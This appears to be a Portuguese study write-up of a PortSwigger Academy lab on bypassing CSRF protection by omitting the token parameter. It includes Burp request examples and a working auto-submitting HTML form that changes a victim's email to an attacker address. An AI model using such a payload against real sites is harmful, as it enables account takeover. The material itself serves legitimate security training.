# Lab 03 — CSRF Where Token Validation Depends on Token Being Present

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-token-being-present
**Categoria:** CSRF

## Objetivo

Bypass de CSRF removendo completamente o parâmetro de token da requisição.

## Vulnerabilidade

A aplicação valida o token CSRF apenas **se ele estiver presente**. Se o parâmetro `csrf` for completamente removido da requisição, a validação não ocorre e a ação é aceita. Modificar o valor do token resulta em erro; removê-lo completamente não.

**Verificação no Burp:**
```
# Com token inválido → rejeita:
POST /my-account/change-email
csrf=VALOR_ERRADO&email=teste@teste.com
→ 400 Invalid CSRF token

# Sem parâmetro csrf → aceita:
POST /my-account/change-email
email=teste@teste.com
→ 302 (sucesso)
```

## Passos para resolver

1. Interceptar requisição POST de mudança de e-mail
2. Tentar modificar o token → confirmar erro 400
3. Remover **completamente** o parâmetro `csrf` → confirmar 302 de sucesso
4. Montar exploit sem campo csrf e entregar à vítima

## Exploit / Payload

```html
<html>
  <body>
    <!-- Observe: sem campo csrf algum -->
    <form method="POST"
          action="https://SEU-LAB-ID.web-security-academy.net/my-account/change-email">
      <input type="hidden" name="email" value="pwned@attacker.com">
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

## Por que funciona

A lógica de validação do servidor executa um fluxo condicional: se o parâmetro `csrf` existe, valida seu valor; se não existe, ignora completamente a verificação. Esse padrão falho — validar apenas quando presente — é equivalente a não ter proteção alguma, pois um atacante simplesmente omite o campo. A presença do cookie de sessão no navegador da vítima é suficiente para autenticar a requisição forjada.
